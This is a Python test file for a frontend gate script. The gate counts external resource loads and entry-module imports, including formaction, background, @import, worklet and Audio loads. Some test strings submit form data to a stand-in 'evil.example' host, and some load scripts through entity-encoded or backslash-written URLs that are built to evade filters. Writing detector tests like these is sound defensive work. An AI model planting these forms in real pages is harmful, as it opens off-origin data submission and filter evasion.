"""cluster25: remaining external-load / entry-pull forms must count.

fix20/cluster23/cluster24/fix21 counted script/link/media tags,
dynamic import/importScripts, base/frame/SVG/imagesrcset, the
network APIs, form action, ping, .src/.href assignment,
setAttribute('src'|'href') and new Request(). Still measured 0
against the 0 external budget: button/input formaction (overrides
the form action), background= attributes, @import with no space
before its string, .poster/.action assignment,
setAttribute('poster'|'action'|'formaction'), new Audio(url),
worklet addModule(url), and URLs written with backslash slashes
or an entity-encoded scheme colon, all of which browsers load or
submit off-origin. In entry.ts, a static import split as
`import` newline `{x} from ...` and a backtick require(`./x`)
pulled a module uncounted against the entry budget.
"""
import importlib.util
import pathlib

ROOT = pathlib.Path(__file__).resolve().parents[1]


def _module():
    spec = importlib.util.spec_from_file_location(
        "jarvis_frontend_gates", ROOT / "scripts" / "frontend_gates.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_external_load_forms_count():
    fg = _module()
    cases = [
        '<button formaction="https://evil.example/x">go</button>',
        '<input formaction="//evil.example/x">',
        '<body background="https://cdn.example/bg.png">',
        '<td background="//cdn.example/bg.png">x</td>',
        "@import'https://cdn.example/x.css';",
        'v.poster = "https://cdn.example/p.png"',
        'f.action = "https://evil.example/collect"',
        "el.setAttribute('poster', 'https://cdn.example/p.png')",
        "el.setAttribute('formaction', '//evil.example/x')",
        'new Audio("https://cdn.example/a.mp3")',
        'CSS.paintWorklet.addModule("https://cdn.example/w.js")',
        'ctx.audioWorklet.addModule("//cdn.example/w.js")',
        '<script src="https:\\\\cdn.example\\x.js"></script>',
        '<script src="https&#58;//cdn.example/x.js"></script>',
        '<img src="https&#x3a;//cdn.example/x.png">',
    ]
    for case in cases:
        assert fg._external_load_count(case) == 1, case


def test_same_origin_forms_stay_uncounted():
    fg = _module()
    for case in [
            '<button formaction="/v1/local">go</button>',
            '<body background="/bg.png">',
            "@import'./local.css';",
            'v.poster = "/p.png"',
            'new Audio("/a.mp3")',
            'CSS.paintWorklet.addModule("/w.js")',
            '<a href="https://example.com">nav</a>']:
        assert fg._external_load_count(case) == 0, case


def test_entry_newline_import_and_backtick_require_count():
    fg = _module()
    assert fg._entry_static_imports(
        'import\n{x} from "./heavy"') == 1
    assert fg._entry_static_imports(
        'import\n"./heavy"') == 1
    assert fg._entry_static_imports(
        'import\ntype {x} from "./heavy"') == 0
    assert fg._entry_static_imports(
        'const h = require(`./heavy`);') == 1
    assert fg._entry_static_imports(
        'import "./a";\nconst h = require("./heavy");') == 2
